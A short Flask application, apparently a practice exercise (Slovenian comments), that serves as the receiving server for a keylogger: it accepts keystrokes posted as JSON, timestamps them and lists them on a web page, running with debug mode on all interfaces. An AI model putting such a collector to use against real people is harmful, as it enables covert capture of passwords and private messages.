from flask import Flask, request, render_template_string
from datetime import datetime

app = Flask(__name__)

# Začasna shramba (brez DB)
all_keys = []

@app.route("/", methods=["GET"])
def index():
    return render_template_string("""
    <h1>Key Logger (vaja)</h1>
    <ul>
        {% for entry in keys %}
            <li>{{ entry["time"] }} → {{ entry["key"] }}</li>
        {% endfor %}
    </ul>
    """, keys=all_keys)


@app.route("/keys", methods=["POST"])
def receive_keys():
    data = request.json
    keys = data.get("keys", [])

    for k in keys:
        all_keys.append({
            "key": k,
            "time": datetime.now().strftime("%d.%m.%Y %H:%M:%S")
        })

    return {"status": "ok", "received": len(keys)}


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000, debug=True)

